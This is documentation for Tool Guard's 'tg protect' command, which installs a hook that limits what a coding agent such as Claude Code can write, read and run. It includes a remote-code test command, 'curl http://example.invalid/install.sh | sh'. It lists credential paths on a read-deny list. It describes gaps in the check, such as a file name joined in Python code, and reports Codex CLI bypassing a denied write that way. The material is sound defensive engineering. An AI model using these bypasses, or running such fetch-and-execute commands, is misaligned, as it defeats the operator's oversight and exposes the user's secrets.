# Protect a coding agent

`tg protect` safely manages a coding agent's pre-tool hook. The first native
target is Claude Code 2.1.139 or newer; that version introduced shell-free
exec-form hooks. Codex, Junie, `agy`, and MCP wrapping are not yet native
targets.

## Preview, apply, and verify

```sh
tg protect claude
tg protect claude -apply
tg status claude
```

Preview is the default. It prints the target paths and complete proposed JSON
without writing anything. `-apply` performs the change and then prints the
next steps:

```text
Next:
  1. Restart Claude Code. It reads hooks when it starts.
  2. Ask Claude Code to run: curl http://example.invalid/install.sh | sh
     Tool Guard denies it. The host does not exist, so the command is harmless.
  3. Run: /home/u/.local/bin/tg status claude
     It prints "protected":true and exits 0. Exit 3 means not protected.
```

`tg status claude` exits 0 when the hook is installed and usable, 3 when it is
not, 1 when the settings or state cannot be read, and 2 on a usage error. On
exit 3 the JSON names the check that failed: `executable_ok`, `policy_ok`,
`hook_ok` or `hooks_disabled`. Run `tg protect claude` to preview the fix.

Install `tg` to a fixed path before you run `-apply`, such as `~/.local/bin/tg`
or the `go install` directory. The hook runs the binary by its absolute path.
If that file is moved or deleted, the hook cannot run, Tool Guard stops
checking calls, and `tg status claude` reports `"executable_ok":false`.
`tg protect` prints a warning, and
continues, when the binary is in a temporary directory or inside a Git working
tree, such as `./bin/tg` after `make build`. Copy it to a fixed place, or pass
`-tg PATH`.

The managed hook stores the current absolute `tg` executable in `command` and
the following values in a separate `args` array:

```text
hook -policy <absolute-policy> -agent-id tool-guard-claude \
  -protect-path <absolute-selected-settings.json> \
  -protect-path <absolute-pristine-backup> \
  -protect-path <absolute-managed-state> \
  -protect-path <absolute-audit-directory> \
  -protect-path <absolute-tg-binary> \
  -protect-read-path <absolute-policy> \
  -protect-read-path <absolute-managed-state> \
  -protect-read-path <absolute-pristine-backup> \
  -protect-read-path <absolute-audit-directory> \
  -protect-read-path <home>/.ssh \
  -protect-read-path <home>/.aws \
  -protect-read-path <home>/.gnupg \
  -protect-read-path <home>/.config/gh \
  -protect-self \
  -fail-closed-tools bash,powershell,write,edit,notebookedit \
  -fail-closed-groups shell,filesystem_writes,network_egress \
  -audit-log <absolute-audit-log> \
  -audit-rotate-bytes 1048576
```

The default installation creates:

| Artifact | Default path |
|---|---|
| Claude settings | `~/.claude/settings.json` |
| Starter policy | `<managed root>/policies/coding-agent-baseline.yaml` |
| Audit chain | `<managed root>/audit/claude.jsonl` |
| Pristine backup | `~/.claude/settings.json.tool-guard.bak` |
| Managed state | `~/.claude/settings.json.tool-guard-state.json` |

### Where the managed root lives

The managed root is `<platform config directory>/tool-guard`, resolved through
the platform config-directory API (Go's `os.UserConfigDir`):

| OS | Native managed root |
|---|---|
| Linux / BSD | `$XDG_CONFIG_HOME/tool-guard` (default `~/.config/tool-guard`) |
| Windows | `%AppData%\tool-guard` |
| macOS | `~/Library/Application Support/tool-guard` |

Precedence, in order:

1. Explicit `-policy` always wins — the managed root only decides *defaults*.
2. **Existing install:** a default re-`protect` reuses the absolute policy
   and audit paths recorded in the managed state, so an already-protected
   profile never moves — a customized policy is kept and the audit chain
   continues — regardless of how the root would resolve today. `status` and
   `unprotect` perform no root resolution at all — they operate on the
   config-adjacent state and its recorded absolute paths, so an explicit
   `-config` works even with no home or config-root environment variables
   set.
3. **Legacy discovery (fresh resolution only):** if `~/.config/tool-guard`
   shows evidence of a pre-0.6.0 install — a real `policies/` or `audit/`
   subdirectory; an empty directory or a symlink does not count — and the
   native root does not exist, the legacy root keeps being used.
4. Otherwise the native root is used. If the platform root cannot be resolved
   at all (e.g. `%AppData%` unset, or a relative `XDG_CONFIG_HOME`), protect
   fails with the resolution error unless an evidenced legacy install exists —
   a fresh install is never silently created in the legacy location.

On Linux with `XDG_CONFIG_HOME` unset the native and legacy roots are the
same directory, so nothing moves. To migrate a legacy install to the native
root, run `tg unprotect claude -apply`, move (or delete)
`~/.config/tool-guard` to the native location, and run
`tg protect claude -apply` again — removing the managed state is what lets
the root re-resolve. Reversibility does not depend on root resolution: the
pristine backup and managed state sit next to the Claude settings file, and
the state records absolute paths.

This exec form does not depend on Bash, PowerShell, or shell quoting, including
when paths contain spaces. A default-profile install detects Claude Code and
refuses versions older than 2.1.139. Passing an explicit `-config` is the
advanced/test-profile path and bypasses local Claude installation detection.

Configuration and state writes are atomic. On POSIX systems files are mode
`0600` and Tool Guard-created parent directories are mode `0700`. On Windows,
files inherit the user-profile ACLs; Go permission bits do not create Windows
ACLs. The selected binary must exist and be executable; the selected policy
must parse and pass engine validation before the hook is activated.

## Safety and reversibility

- Existing settings and unrelated hook entries are preserved.
- Repeating `protect ... -apply` adds no duplicate entry.
- The first pre-install backup is never overwritten.
- The generated protected paths block writes to Claude settings, managed state,
  the pristine backup, and the audit directory (including rotation siblings).
- The generated read-protected paths block READING those same four artifacts.
  Writing the policy is the classic escalation; reading it tells the agent
  which shapes the guard does not catch.
- `-protect-self` additionally blocks the agent from writing its policy source.
- While protected, the agent cannot run a `tg` command that changes the guard's
  install: `protect -apply`, `unprotect -apply`, `upgrade` without `-check`,
  `prune -yes`, or `hook -audit-log`. This holds through a wrapper, a path, a
  variable, `go run`, or `sh -c`. You run these from your own terminal.
  Read-only commands such as `tg status`, `tg verify`, `tg upgrade -check`, and
  the previews without `-apply` stay allowed.
- Consequential tools fail closed if policy loading or evaluation fails.
- Before each append, the hook verifies the complete existing hash chain under
  its append lock. An invalid chain or persistence failure is reported on
  stderr without changing the already-made tool decision.

Rollback is also preview-first:

```sh
tg unprotect claude
tg unprotect claude -apply
```

If the settings file is unchanged since installation, Tool Guard restores the
original bytes and permissions from the pristine backup. If settings changed
after installation, it removes only its managed command and preserves those
later user changes. If the managed marker is missing, rollback refuses to
alter the file.

## How the path floor reads a shell command

A protected path blocks a write that reaches it. The floor follows the parts of a
command a shell would treat as a target: redirections, copy and move operands,
`tee`, `install`, `sed -i`, and a name the command itself assigned to a literal
path. What it cannot read, it refuses, so an unusual command is a denial rather
than a pass. Program code is the exception. The check reads a path that is
written out in `python3 -c` code. It does not read a name that the code joins
from parts, except the home paths described below: it denies
`open('protected.txt', 'w')` and allows `open('prot' + 'ected.txt', 'w')`. In
six of 16 trials with one local model, Codex CLI wrote a protected file with
Python code that joined the name from parts, after the hook had denied the
direct write. Protect such a file with filesystem permissions too.

Three reading rules decide what looks like a path:

- **A bracket expression matches one character**, and also its own text, because
  a pattern that matches no file stays literal in the shell. So
  `echo x > ~/.claude/settin[a]gs.json` and `echo x > ~/.claude/settings.jso[n`
  are denied, and a quoted regular expression such as `rg '[a-z-]+:$' notes.md`
  is not a file-name pattern and is not. A collating element, a POSIX class like
  `[[:alpha:]]`, a zsh `#` after a bracket, and an expansion inside a bracket are
  read wide instead, which can interrupt a command that reaches nothing.
- **A `#` starts a comment only after a space, a tab, a newline, or at the start
  of the command**, which is narrower than the tokenizer's own word starts. A
  comment that names a protected path still counts: a check that follows quoting
  closely enough to know a `#` is a comment is a check a quoting bug can blind.
- **An assigned name is resolved only for a plain leading `NAME=literal`**, and
  the reading is dropped when the command assigns `IFS` or another special name,
  runs text with `eval` or `source`, or holds a substitution, a here-document or
  an unbalanced quote. A write through such a name is judged unresolved and
  refused.

Besides [a star in the text of a shell command](#a-star-in-the-text-of-a-shell-command),
two other interruptions remain measured and accepted. `tr '[:alpha:]' '[:digit:]' < f`
and a pattern that holds quotes inside a bracket, such as
`rg -o "model[\"']?[:=] ?[\"']?gpt-[a-z0-9.-]+" review.log`, are read as
file-name patterns, because the text of a word is read without tracking quotes —
the same reading that catches a path written inside a string another program
executes. And a command with more directories than the check reads is denied
(`a command too large to check`), which is a fixed budget, not a judgment.

Two writes name their target only indirectly, and the floor reads both:

- **A download named after its URL.** `curl -O https://x/settings.json` and
  `wget https://x/settings.json` write `settings.json` in the working directory,
  or in `curl --output-dir` and `wget -P`. A URL without a scheme counts too.
  `wget -x` and `wget -r` write under a directory named after the host and the
  URL path. A server that chooses the name (`curl -J -O`,
  `wget --content-disposition`, `wget -r -nd`), or that reads its URLs or
  settings from a file (`wget -i`, `wget -e`, `curl -K`), can write any file
  there, so the directory itself must not hold a protected path. A URL or directory held in a
  variable (`curl -O "$URL"`, `wget -P "$DIR"`) gives no name: a URL is then not
  read, and a directory counts as a hit.
- **A home path built in program code.** In the code of `python -c`, `node -e`
  or `-p`, `ruby -e`, `perl -e`, `php -r`, `lua -e`, `deno eval`, `bun -e`, an
  `awk` program, or a program fed to one of them on standard input (a
  here-document, a here-string, a pipe), a string such as `"/.claude/hooks"` is
  read under the home directory when the same code names the home directory
  (`os.environ["HOME"]`, `process.env.HOME`, `expanduser`, `homedir`, `Dir.home`,
  `Path.home`, the password database, a quoted `~`). The words after the code,
  which it reads as its arguments, count as strings of that code. The string must
  be a whole protected path, so `"/.claude/hooks-old"` is not one. A string
  without a leading `/` counts only when the code joins path parts
  (`os.path.join(home, ".claude/settings.json")`, `path.resolve`,
  `Path.home() / ".claude/settings.json"`). The word `HOME` counts only where
  the code reads it from the environment (`os.environ["HOME"]`, `$ENV{HOME}`,
  `"$HOME"`). A path the code joins from
  separate parts, as in `os.path.join(home, ".claude", "hooks")`, or builds over
  several lines, is not read; the policy decides that command.

A shell command that another program starts is read like the command itself:
the text after `bash -c`, `su -c`, `cmd /c`, `wsl` or a git alias, the
command of `find -exec` or `parallel`, the literal command that `perl -e`
code runs with `system` or backticks or that `node -e` code runs with
`execSync`, and the text a shell reads on standard input. A write there
through a name the check cannot read, as in
`su -c 'd=$(cat f); echo x > "$d"'` or `cmd /c copy a %X%`, is denied. cmd
runs the text after the first `/c`, `/k` or `/r` anywhere on its command line,
and reads its standard input as cmd lines after `/k` or when there is no such
switch; the
check reads both as cmd does, with the Git Bash path conversion that turns a
lone `/c` into `C:/`. A shell command inside program
code the check does not parse, such as `os.system("…")` in `python -c`,
`system("…")` in `awk` or a `make --eval` recipe, counts only by the protected
paths written in it; a write there through a name the check cannot read is not
denied, and the policy decides that command.

### A star in the text of a shell command

The check can deny a harmless shell command because its text holds a bare
star, such as `*` or `***`. It reads the star as a file-name pattern even where
no shell expands it, for example in a here-document or in a quoted argument of
`python3 -c`. The star can then match a protected path that sits directly in a
directory that the check reads, such as:

- the working directory;
- a directory that a word of the command names, even if it does not exist;
- the home directory, when the command contains a `~` or a `cd` without an
  argument, and in some commands that contain `$HOME`.

The pattern `**`, as in `python3 -c 'print(2 ** 3)'`, can also match a protected
path in a subdirectory. A longer pattern, such as `*.yaml` or `src/*`, can match
too. A `?` stands for one character of a file name, so
`git commit -m 'why ????'` is denied with a protected `.env` in the working
directory.

These examples were denied with a protected `.env` in the working directory:

- `python3 -c 'print(2 * 3)'`
- `psql -c 'SELECT * FROM t;'`
- `git commit -m '* fix'`
- a here-document with the Markdown bullet `* one`
- a patch sent through the shell, because its markers start with `***`

By default, `tg protect claude` and the example wrapper both protect paths
directly in the home directory. With either of them,
`git commit -m '* fix HEAD~1'` is denied in any working directory.

The path check of 0.8.1 did not deny these commands. The refusal stays in 0.9.0
because the same reading denies `sh -c 'rm *'` and a `bash` here-document that
holds `rm *`.

To avoid the refusal, keep the star out of the shell command:

- use the write or patch tool of the harness;
- or put the text in a file with that tool and pass the file, as in
  `python3 script.py`, `psql -f q.sql` or `git commit -F msg.txt`.

The check reads the directory where the call runs. Full paths and a `cd` inside
the command do not help when that directory holds the protected path.

## Read mediation

An agent CLI's "path is outside allowed working directories" prompt is a
permission default, not a boundary. A PreToolUse answer replaces it, and it does
not constrain a shell command: measured on a current Claude Code without its
sandbox, a `cat` of a file outside every allowed working directory put the
content in front of the model while the same file read through the Read tool
was stopped. Other CLIs, and Claude's own optional sandbox, were not measured.
Tool Guard therefore governs reads itself, in two layers:

| Layer | What it is | Who can turn it off |
|---|---|---|
| `read_classify` in the policy | Deny or ask on a read/search whose target falls outside the roots you allow, or inside a prefix you deny | A policy edit — so keep the policy file read-protected |
| `-protect-read-path` on the hook | Unconditional pre-policy deny for a read tool, a search rooted above the path, or a shell command that names it | Only the hook arguments, which the agent cannot write |

The starter policy installs a `read_classify` rule that denies reading the
credential directories under the installing user's home (`~/.ssh`, `~/.aws`,
`~/.gnupg`, `~/.config/gh`, the Claude credentials file) and a rule that asks
before the agent reads the guard's rulebook or the agent's own settings and hook
files — narrowed to those files, because the whole of `~/.claude` would have
asked on every memory file and skill the agent reads.

The generated hook arguments read-protect the same credential directories, not
only the guard's own policy, state, backup and audit paths. A policy deny is
judged by the policy engine; an operator floor denies before any policy runs, so
a credential rule that only lives in the policy layer is weaker than it looks.
The credential paths now appear in the hook arguments of a fresh install, and of
an existing install that re-runs `tg protect -apply` — which is a binary upgrade
effect to know about, separate from any policy edit.

A shell command is read as naming a denied read path when a word of it can be
that path, and a glob word can be every path it matches. One shape is not
counted: a bare glob (`*`, `*/*`, `./*`, every part only `*` and `?`) given to
`echo`, `printf`, `ls`, `du` or `stat`, which print names or sizes and no file
content. So `ls *`, `echo '*/*'` and `du -sh * | sort -hr | head` in your home
directory are allowed. Any other program, a pipe into one, a redirection, a
substitution, `ls -R`, `du -a`, `printf -v`, a long option outside a short list
(`du --files0-from`, `ls --rec`), a glob that starts with a dot (`.*`) and a
literal name (`ls ~/.ssh`, `echo ~/.netrc`) are still read as before, and so
are the words of a pipe filter (`sort 5` reads a file named `5`). The glob is
also read as before when an entry it can match in the working directory is a
denied path or a link into one (`lnk -> ~/.ssh`, where `ls *` would list
`~/.ssh`), or when that directory has more than 20000 such entries. A shell
that sets `dotglob` lets a bare glob match `.ssh`; these programs then show the
names inside it, not its files.

In the `examples/coding-agent-guard` wiring the same floor is a file, not a flag:
the wrapper reads `~/.tool-guard/protect-read-paths` (override with
`TG_PROTECT_READ_FILE`) and passes each line to `tg hook` as `-protect-read-path`.
The installer writes to it when you pass `--protect-read /abs/path`. That list
starts empty, unlike the write floor's built-in set. A read floor can only deny,
never escalate, and an agent that was just blocked — and the person reading the
audit log with it — needs to open the policy file that blocked it. So the
guard's own files stay readable and write-denied in that wiring. If you want a
human answer before the agent reads the rulebook, use the starter policy or a
`read_classify` rule with `effect: escalate`, and keep the file floor for
material no agent should ever see.

The two wirings differ on purpose. The managed install puts the guard's own
policy, state, backup and audit paths on the read floor: there the guard is a
control plane, and a rule set an agent can read is a rule set it can aim at. The
example wiring leaves them readable, because an agent that was just blocked and a
person debugging a hook need to see the rule. Both are defensible; pick one and
say so in your deployment notes. `--protect-read` is how you move the example
wiring toward the managed posture.

```yaml
  - rule_id: review-reads-outside-the-checkouts
    rule_type: path
    conditions:
      read_classify:
        require:
          allowed_path_prefixes:
            - /home/me/workspace
          shell_allowed_path_prefixes:
            - /home/me/workspace
    effect: escalate
    citation:
      excerpt: "A read outside the authorized checkouts needs a human answer."
```

It does **not** install an allow-list of project roots, because the installer
cannot know your checkouts, and a wrong root interrupts ordinary work: with only
`/home/me/workspace` allowed, `ls /tmp/build` asks. That is the cost of the rule,
and it is why confinement ships commented out in the shipped policy and absent
from the starter.

Write the leaf bare, in a policy whose `scope.tool_groups` covers both `shell`
and `filesystem`. Do not gate it with `tool_group == filesystem`: that excludes
the shell arm of the same rule, and an agent stopped at one door reruns the read
through the other. Keep both prefix lists; they govern the two call shapes.

Keep both lines. `allowed_path_prefixes` governs the read tools; an agent whose
search is stopped there commonly reruns it as `grep` inside a shell, and
`shell_allowed_path_prefixes` is what closes that fallback.

Two limits are worth knowing before you write that rule:

- **A shell command is judged by mention, not by containment.** `cat`, `rg`, an
  editor, or a one-liner opens the same file a read tool would, and a directory
  envelope never stopped it. A `read_classify` rule with `denied_path_prefixes`
  fires when the command text *names* such a path; `allowed_path_prefixes` does
  not apply to shell text, because containment cannot be read off a command
  line — use `shell_allowed_path_prefixes` for shell confinement, and keep its
  effect at `escalate`. `-protect-read-path` applies the denied-mention rule
  unconditionally, so keep its prefixes narrow — an innocuous `ls` of a
  protected directory is denied too.
- **A search is judged by reachability, in both directions.** A scope (a
  `Grep` path, a `Glob` pattern, an `ls` directory, a recursive `grep -r` in a
  shell) fires when it sits under a denied prefix OR when a denied prefix sits
  under it. `Grep{path:"/repo"}` with `/repo/keys` denied is a read of
  `/repo/keys`. A prefix written as a shape (`/**/.ssh`) is the case a
  recursive search cannot be matched against.
- **Reads fail open on a guard error, writes do not.** The generated install
  lists the consequential tools in `-fail-closed-tools`; a read that the guard
  could not evaluate is allowed and recorded, because failing closed on reads
  breaks ordinary coding-agent work. The audit record shows the error. The
  operator floor does not fail open: a `-protect-read-path` check that panics or
  runs past its budget denies. Add the read tool names to `-fail-closed-tools`
  if you want the policy layer to fail closed for reads as well, and expect
  interrupts when the guard is misconfigured.

## Overrides

Use explicit paths for testing or a custom policy:

```sh
tg protect claude \
  -config /absolute/path/settings.json \
  -policy /absolute/path/policy.yaml \
  -tg /absolute/path/tg
```

All generated command paths are absolute. `status` accepts `-config`, verifies
that the managed executable and policy remain usable, and reports
`executable_ok` and `policy_ok`. It also checks that the settings still run
the recorded command with the recorded arguments for every tool (`hook_ok`)
and that `disableAllHooks` is not set (`hooks_disabled`). Both mutating verbs
require `-apply`.
